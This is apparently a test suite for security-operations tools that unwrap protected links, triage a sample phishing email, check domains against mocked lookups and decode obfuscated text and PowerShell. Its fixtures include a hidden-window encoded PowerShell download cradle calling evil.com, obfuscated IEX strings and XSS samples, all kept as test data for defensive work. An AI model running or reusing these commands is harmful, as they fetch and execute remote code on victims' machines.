/**
 * Tests for the SOC operations.
 *
 * @license Apache-2.0
 */

import zlib from "node:zlib";
import assert from "assert";
import TestRegister from "../../lib/TestRegister.mjs";
import it from "../assertionHandler.mjs";
import { defang, extractIndicators, lookupRegistration, lookupReputation, refang, unwrapLinksInText, unwrapURL } from "../../../src/core/lib/SOC.mjs";
import TriageEmailAndLinks from "../../../src/core/operations/TriageEmailAndLinks.mjs";
import AnalyseEmailHeaders from "../../../src/core/operations/AnalyseEmailHeaders.mjs";
import DeobfuscatePowerShell from "../../../src/core/operations/DeobfuscatePowerShell.mjs";
import GuessObfuscatedText from "../../../src/core/operations/GuessObfuscatedText.mjs";
import chef from "../../../src/node/index.mjs";

const SAFELINK = "https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Flogin.evil-site.com%2Fa%3Fb%3D1%2B2%26c%3D3&data=05%7C02%7Cuser%40corp.com%7Cabc&sdata=xyz%3D&reserved=0";

const EMAIL = [
    "Return-Path: <bounce@mailer.example.net>",
    "Received: from mx.corp.com (10.0.0.5) by mbx.corp.com with ESMTPS; Fri, 1 Jan 2027 08:00:10 +0000",
    "Received: from bad.example.net (bad.example.net [203.0.113.9])",
    "\tby mx.corp.com with ESMTP id 1; Fri, 1 Jan 2027 10:00:05 +0200",
    "Authentication-Results: mx.corp.com; spf=softfail smtp.mailfrom=example.net;",
    " dkim=none; dmarc=fail action=none header.from=paypal.com",
    "From: =?utf-8?B?UGF5UGFsIDxzZXJ2aWNlQHBheXBhbC5jb20+?= <x@example.org>",
    "Reply-To: help@other-domain.com",
    "Subject: =?utf-8?Q?=CE=93=CE=B5=CE=B9=CE=B1?=",
    "MIME-Version: 1.0",
    "Content-Type: multipart/mixed; boundary=\"b+1\"",
    "",
    "--b+1",
    "Content-Type: text/html; charset=utf-8",
    "Content-Transfer-Encoding: quoted-printable",
    "",
    "<html><a href=3D\"" + SAFELINK.replace(/&/g, "&amp;").replace(/=/g, "=3D").replace("evil-site", "evil-=\r\nsite") + "\">www.paypal.com</a>",
    "<script src=3D'https://cdn.example.org/x.js'></script>see docs.example.co.uk, not invoice.zip</html>",
    "--b+1",
    "Content-Type: application/pdf; name=\"inv.pdf\"",
    "Content-Transfer-Encoding: base64",
    "",
    "JVBERi0=",
    "--b+1--",
    ""
].join("\r\n");

/**
 * Runs a test with a fake network.
 *
 * @param {Function} handler - Takes a URL and returns [status, body]
 * @param {Function} test - Takes the list of URLs that were requested
 */
async function withFetch(handler, test) {
    const original = globalThis.fetch,
        requested = [];
    globalThis.fetch = async url => {
        requested.push(String(url));
        const [status, body] = handler(String(url));
        return {status, ok: status === 200, json: async () => body};
    };
    try {
        await test(requested);
    } finally {
        globalThis.fetch = original;
    }
}

const network = url => {
    if (url.startsWith("https://data.iana.org/")) return [200, {services: [[["com", "org", "net", "io"], ["https://rdap.test/"]]]}];
    if (url === "https://rdap.test/domain/evil-site.com") return [200, {
        events: [{eventAction: "registration", eventDate: new Date(Date.now() - 3.5 * 86400000).toISOString()}],
        entities: [{roles: ["registrar"], vcardArray: ["vcard", [["fn", {}, "text", "Shady <b>Inc</b>"]]]}]
    }];
    if (url === "https://rdap.test/domain/github.io") return [200, {events: [{eventAction: "registration", eventDate: "2013-03-08T00:00:00Z"}]}];
    if (url.startsWith("https://rdap.test/")) return [404, null];
    if (url.includes("name=evil-site.com")) return [200, {Status: 0, Answer: [{data: url.includes("security.") ? "0.0.0.0" : "203.0.113.1"}]}];
    if (url.includes("name=gone.com")) return [200, {Status: 3}];
    return [200, {Status: 0, Answer: [{data: "203.0.113.2"}]}];
};

const ps = (input, layers=false) => new DeobfuscatePowerShell().run(input, [layers]);

TestRegister.addApiTests([
    it("SOC: unwraps Safe Links", () => {
        assert.deepEqual(unwrapURL(SAFELINK), {url: "https://login.evil-site.com/a?b=1+2&c=3", services: ["Microsoft Safe Links"]});
    }),

    it("SOC: unwraps Proofpoint v1, v2 and v3", () => {
        assert.equal(unwrapURL("https://urldefense.proofpoint.com/v1/url?u=http://www.bouncycastle.org/&k=abc").url, "http://www.bouncycastle.org/");
        assert.equal(unwrapURL("https://urldefense.proofpoint.com/v2/url?u=https-3A__evil-2Dsite.com_a-5Fb&d=DwMF").url, "https://evil-site.com/a_b");
        assert.equal(unwrapURL("https://urldefense.com/v3/__https://google.com:443/search?q=a*test&gs=ps__;Kw!-612Flbf0JvQ3kNJkRi5Jg!Ue6tQudNKaShHg93trcdjqDP8se2ySE65jyCIe2K1D_uNjZ1Lnf6YLQERujngZv9UWf66ujQIQ$").url, "https://google.com:443/search?q=a+test&gs=ps");
        assert.equal(unwrapURL("https://urldefense.us/v3/__https:/a.com/x**By__;Kysr!!abc!def$").url, "https://a.com/x+++y");
    }),

    it("SOC: unwraps links that are wrapped twice, and the other services", () => {
        const inner = "https://linkprotect.cudasvc.com/url?a=https%3a%2f%2fevil.com%2fx&c=E,1";
        assert.deepEqual(unwrapURL("https://nam02.safelinks.protection.outlook.com/?url=" + encodeURIComponent(inner)), {url: "https://evil.com/x", services: ["Microsoft Safe Links", "Barracuda Link Protection"]});
        assert.equal(unwrapURL("https://secure-web.cisco.com/1abc/https%3A%2F%2Fevil.com%2Fx").url, "https://evil.com/x");
        assert.equal(unwrapURL("https://eu-west-1.protection.sophos.com/?d=evil.com&u=aHR0cHM6Ly9ldmlsLmNvbS94&i=1").url, "https://evil.com/x");
        assert.equal(unwrapURL("https://www.google.com/url?q=https://evil.com/x&sa=D").url, "https://evil.com/x");
    }),

    it("SOC: does not trust lookalike wrappers or results that are not links", () => {
        const fake = "https://safelinks.protection.outlook.com.evil.com/?url=https%3A%2F%2Fgood.com";
        assert.equal(unwrapURL(fake).url, fake);
        const script = "https://eur01.safelinks.protection.outlook.com/?url=javascript%3Aalert(1)";
        assert.equal(unwrapURL(script).url, script);
        assert.equal(unwrapURL("https://www.google.com/search?q=x").services.length, 0);
    }),

    it("SOC: unwraps links in text and keeps the punctuation", () => {
        assert.equal(unwrapLinksInText(`Go to (${SAFELINK}). Or https://a.com/x_(y), ok?`), "Go to (https://login.evil-site.com/a?b=1+2&c=3). Or https://a.com/x_(y), ok?");
    }),

    it("SOC: defangs and refangs", () => {
        assert.equal(defang("https://a.b.com/x?u=http://c.com"), "hxxps[://]a[.]b[.]com/x?u=http://c[.]com");
        assert.equal(refang(defang("https://a.b.com/x")), "https://a.b.com/x");
        assert.equal(refang("user[at]evil[dot]com hxxp[:]//x(.)y"), "user@evil.com http://x.y");
    }),

    it("SOC: reads a MIME email", () => {
        const result = extractIndicators(EMAIL),
            host = name => result.domains.find(d => d.host === name);
        assert.equal(result.subject, "Γεια");
        assert.deepEqual(result.attachments, ["inv.pdf"]);
        assert.deepEqual(result.urls.map(u => u.url), ["https://login.evil-site.com/a?b=1+2&c=3", "https://cdn.example.org/x.js"]);
        assert.deepEqual(host("login.evil-site.com").notes, ["Link text shows www.paypal.com"]);
        assert.equal(host("login.evil-site.com").registrable, "evil-site.com");
        assert.deepEqual(host("other-domain.com").sources, ["Reply-To"]);
        assert.equal(host("docs.example.co.uk").registrable, "example.co.uk");
        assert.equal(host("invoice.zip").lookup, false);
        assert.ok(!result.domains.some(d => d.host.includes("safelinks")));
    }),

    it("SOC: reads plain and defanged text", () => {
        const result = extractIndicators("Note: see hxxps[://]evil[.]com/a, 1.2.3.4 http://5.6.7.8/x and bob@sub.test.gr. Report.docx e.g. https://microsoft.com@bad.ru/ www.evil.com", ["test.gr"]);
        assert.deepEqual(result.domains.map(d => d.host), ["evil.com", "5.6.7.8", "bad.ru", "www.evil.com"]);
        assert.equal(result.domains[1].type, "ip");
        assert.equal(result.domains[2].notes.length, 1);
        assert.equal(extractIndicators("https://gov.gr/ report.docx").domains[0].lookup, true);
        assert.equal(extractIndicators("report.docx").domains.length, 0);
    }),

    it("SOC: handles long hostile input quickly", () => {
        const start = Date.now();
        for (const text of ["a.".repeat(50000), "a-".repeat(50000), "<a ".repeat(30000), "&#".repeat(50000), "a@".repeat(50000), "<a href=\"".repeat(10000)]) extractIndicators(text);
        assert.ok(Date.now() - start < 10000, `took ${Date.now() - start} ms`);
    }),

    it("SOC: looks up registration", () => withFetch(network, async () => {
        const found = await lookupRegistration("evil-site.com");
        assert.equal(found.status, "found");
        assert.equal(found.ageDays, 3);
        assert.equal((await lookupRegistration("someone.github.io")).parent, true);
        assert.equal((await lookupRegistration("nothing.com")).status, "unregistered");
        assert.equal((await lookupRegistration("site.gr")).status, "unavailable");
    })),

    it("SOC: looks up reputation", () => withFetch(network, async () => {
        assert.equal((await lookupReputation("evil-site.com")).status, "blocked");
        assert.equal((await lookupReputation("gone.com")).status, "unresolved");
        assert.equal((await lookupReputation("fine.com")).status, "unlisted");
    })),

    it("SOC: reads Cloudflare's own block notice", () => withFetch(() => [200, {Status: 0, Answer: [{data: "0.0.0.0"}], Comment: ["EDE(16): Censored"]}], async requested => {
        assert.equal((await lookupReputation("malware.testcategory.com")).status, "blocked");
        assert.equal(requested.length, 1);
    })),

    it("SOC: checks full host names only when asked", () => withFetch(network, async requested => {
        await new TriageEmailAndLinks().run("http://a.fine.com/x", [true, true, true, 25, ""]);
        assert.ok(requested.some(u => u.includes("dns-query?name=a.fine.com")));
        assert.ok(requested.some(u => u.endsWith("/domain/fine.com")));
    })),

    it("SOC: a failed lookup is never shown as safe", () => withFetch(() => [500, null], async () => {
        assert.equal((await lookupReputation("fine.com")).status, "error");
    })),

    it("SOC: triage sends only registrable domains and escapes its output", () => withFetch(network, async requested => {
        const op = new TriageEmailAndLinks(),
            html = op.present(await op.run(EMAIL + "<img src=x onerror=alert(1)>", [true, true, false, 25, ""]));
        assert.ok(html.includes("NEW: "));
        assert.ok(html.includes("Blocked as malicious"));
        assert.ok(html.includes("https://www.virustotal.com/gui/domain/login.evil-site.com"));
        assert.ok(html.includes("login[.]evil-site[.]com"));
        assert.ok(!html.includes("<img"));
        assert.ok(!requested.some(u => /login|invoice|b=1/.test(u)), requested.join("\n"));
    })),

    it("SOC: triage explains its verdict", () => withFetch(network, async () => {
        const op = new TriageEmailAndLinks(),
            bad = (await op.run(EMAIL, [true, true, false, 25, ""])).verdict,
            fine = (await op.run("https://fine.com/", [true, true, false, 25, ""])).verdict;
        assert.equal(bad.label, "Malicious");
        assert.equal(bad.score, 100);
        assert.deepEqual(bad.reasons.map(reason => reason.points), [70, 25, 25, 25, 15]);
        assert.deepEqual(fine, {label: "Nothing found", score: 0, reasons: []});
    })),

    it("SOC: triage counts failed sender authentication once", async () => {
        const op = new TriageEmailAndLinks(),
            reasons = async results => (await op.run(
                `Authentication-Results: mx.corp.com; ${results}\nFrom: a@example.com\nSubject: x\n\nhello`, [false, false, false, 25, ""]
            )).verdict.reasons.map(reason => reason.points);
        assert.deepEqual(await reasons("spf=fail; dkim=none; dmarc=fail"), [25]);
        assert.deepEqual(await reasons("spf=softfail; dkim=none"), [15]);
        assert.deepEqual(await reasons("spf=fail; dkim=pass; dmarc=pass"), []);
        assert.deepEqual(await reasons("spf=none; dkim=none; dmarc=none"), []);
    }),

    it("SOC: guesses how a text was hidden, with a recipe that gives the same result", async () => {
        const url = "http://evil.example.com/a.exe",
            command = "powershell -nop -w hidden -c IEX",
            sentence = "The quick brown fox jumps over the lazy dog near the river bank",
            greek = "\u0391\u03c5\u03c4\u03cc \u03b5\u03af\u03bd\u03b1\u03b9 \u03ad\u03bd\u03b1 \u03ba\u03c1\u03c5\u03c6\u03cc \u03bc\u03ae\u03bd\u03c5\u03bc\u03b1",
            bytes = text => Buffer.from(text, "utf8"),
            xor = (text, key) => Buffer.from(bytes(text).map((b, i) => b ^ key[i % key.length])),
            base64 = data => Buffer.from(data).toString("base64"),
            reverse = text => Array.from(text).reverse().join("");

        for (const [expected, hidden] of [
            [url, base64(url)],
            [url, base64(base64(base64(url)))],
            [url, reverse(base64(url))],
            [url, chef.ROT13(base64(url)).toString()],
            [url, "uggc://rivy.rknzcyr.pbz/n.rkr"],
            [url, `var p = atob("${base64(url)}"); run(p);`],
            [url, `document.write(String.fromCharCode(${Array.from(bytes(url)).join(",")}));`],
            [url, Array.from(bytes(url)).map(b => "\\x" + b.toString(16)).join("")],
            [command, Array.from(bytes(command)).map(b => b.toString(8).padStart(3, "0")).join(" ")],
            [command, Array.from(bytes(command)).map(b => b.toString(2).padStart(8, "0")).join(" ")],
            [command, base64(Buffer.from(command, "utf16le"))],
            [command, base64(xor(command, [0x5a]))],
            [sentence, base64(zlib.gzipSync(sentence))],
            [sentence, base64(zlib.deflateRawSync(sentence))],
            [sentence, xor(sentence.repeat(3), [0x13, 0x37, 0xc0, 0xde]).toString("hex")],
            [url, xor(url, bytes("secret")).toString("hex")],
            [greek, base64(greek)],
            [greek, xor(greek, [0xa7]).toString("hex")]
        ]) {
            const {guesses} = new GuessObfuscatedText().run(new Uint8Array(bytes(hidden)).buffer, [""]);
            assert.ok(guesses.length, `No guess for ${hidden}`);
            assert.ok(guesses[0].text.startsWith(expected), `${hidden} gave ${guesses[0].text}`);
            const baked = await chef.bake(hidden, guesses[0].recipe);
            assert.equal(Buffer.from(await baked.get("array buffer")).toString("utf8").trim(), guesses[0].text.trim());
        }
    }),

    it("SOC: does not claim to decode what can't be guessed", () => {
        const op = new GuessObfuscatedText(),
            guess = text => op.run(new Uint8Array(Buffer.from(text)).buffer, [""]);
        assert.ok(guess("5f4dcc3b5aa765d61d8327deb882cf99").hint.includes("MD5"));
        assert.deepEqual(guess("5f4dcc3b5aa765d61d8327deb882cf99").guesses, []);
        assert.deepEqual(guess("q83vASNFZ4mrze8BI0VniZf8x2mPqL0eYw==").guesses, []);
        const plain = guess("Hello, the meeting is at ten in the large room.");
        assert.deepEqual(plain.guesses, []);
        assert.ok(plain.readable);
        assert.deepEqual(guess("").guesses, []);
        // Unpacks to 50 MB
        assert.deepEqual(guess(zlib.gzipSync(Buffer.alloc(50000000)).toString("base64")).guesses, []);
    }),

    it("SOC: an expected word decides between guesses", () => {
        const op = new GuessObfuscatedText(),
            {guesses} = op.run(new Uint8Array(Buffer.from("Khoor")).buffer, ["hello"]);
        assert.equal(guesses[0].text, "Hello");
        assert.deepEqual(guesses[0].recipe, [{op: "ROT13", args: [true, true, false, 23]}]);
        assert.ok(op.present({guesses, hint: "", readable: false}).includes("Letters rotated by 23"));
    }),

    it("SOC: triage has buttons that copy the domains, normal and defanged", async () => {
        const op = new TriageEmailAndLinks(),
            html = op.present(await op.run("https://a.com/?x=\"1 https://b.com/", [false, false, false, 25, ""]));
        for (const text of ["a.com", "a[.]com", "a.com\nb.com", "a[.]com\nb[.]com"]) {
            assert.ok(html.includes(`data-copy="${text}"`), text);
        }
    }),

    it("SOC: triage shows a failed lookup", () => withFetch(() => [500, null], async () => {
        const op = new TriageEmailAndLinks(),
            html = op.present(await op.run("https://fine.com/", [true, true, false, 25, ""]));
        assert.ok(html.includes("Cloudflare malware filter: 1 failed"));
        assert.ok(html.includes("does not mean that the email is safe"));
    })),

    it("SOC: triage sends nothing when the lookups are off", () => withFetch(network, async requested => {
        const op = new TriageEmailAndLinks(),
            html = op.present(await op.run(EMAIL, [false, false, false, 25, ""]));
        assert.equal(requested.length, 0);
        assert.ok(html.includes("Nothing was sent out."));
    })),

    it("SOC: analyses email headers", () => {
        const op = new AnalyseEmailHeaders(),
            result = op.run(EMAIL, []),
            warnings = result.findings.filter(f => f.level === "warning").map(f => f.text);
        assert.deepEqual(result.authentication, {server: "mx.corp.com", spf: "softfail", dkim: "none", dmarc: "fail"});
        assert.deepEqual(warnings, [
            "SPF result is softfail", "DMARC result is fail",
            "Replies go to another domain: help@other-domain.com",
            "The display name shows another address: service@paypal.com"
        ]);
        assert.equal(result.hops[0].ip, "203.0.113.9");
        assert.equal(result.hops[1].delaySeconds, 5);
        assert.equal(result.hops[1].privateIP, true);
        assert.ok(op.present(result).includes("softfail"));
    }),

    it("SOC: decodes encoded PowerShell commands", () => {
        const command = Buffer.from("IEX (New-Object Net.WebClient).DownloadString('http://evil.com/a.ps1')", "utf16le").toString("base64");
        assert.equal(ps("powershell.exe -nop -w hidden -enc " + command), "IEX (New-Object Net.WebClient).DownloadString('http://evil.com/a.ps1')");
        assert.ok(ps("p^owers^hell -e^c " + command, true).includes("===== Layer 2 of 2 ====="));
    }),

    it("SOC: decompresses PowerShell payloads", () => {
        const gz = zlib.gzipSync("Write-Host 'gzip'").toString("base64"),
            deflate = zlib.deflateRawSync("Write-Host 'deflate'").toString("base64");
        assert.equal(ps(`IEX(New-Object IO.StreamReader(New-Object IO.Compression.GzipStream([IO.MemoryStream][Convert]::FromBase64String("${gz}"),0))).ReadToEnd()`), "Write-Host 'gzip'");
        assert.equal(ps(`(New-Object IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('${deflate}'),0))`), "Write-Host 'deflate'");
    }),

    it("SOC: simplifies PowerShell strings", () => {
        assert.equal(ps("&('I'+'EX') \"ht\"+'tp://evil.com'"), "IEX 'http://evil.com'");
        assert.equal(ps("(\"{1}{0}\" -f 'ject','New-Ob')"), "'New-Object'");
        assert.equal(ps("I`nv`oKe-Ex`pression"), "InvoKe-Expression");
        assert.equal(ps("[char]73+[char]0x45+([char]88)"), "'IEX'");
        assert.equal(ps("-join('a','b','c')"), "'abc'");
        assert.equal(ps("([char[]](73,69,88) -join '')"), "'IEX'");
        assert.equal(ps("-join 'XEI'[-1..-3]"), "'IEX'");
        assert.equal(ps("'hXXp://a'.Replace('XX','tt')"), "'http://a'");
        assert.equal(ps("'it''s' -replace 'S','x'"), "'it''x'");
    }),

    it("SOC: leaves ordinary PowerShell alone", () => {
        for (const script of ["Get-ChildItem -Path \"$env:TEMP\\x\" | Where-Object { $_.Name -eq 'a' }", "foo('a')", "Write-Host \"a`nb\"", "$x = $a + 'b'"]) {
            assert.equal(ps(script), script);
        }
    })
]);
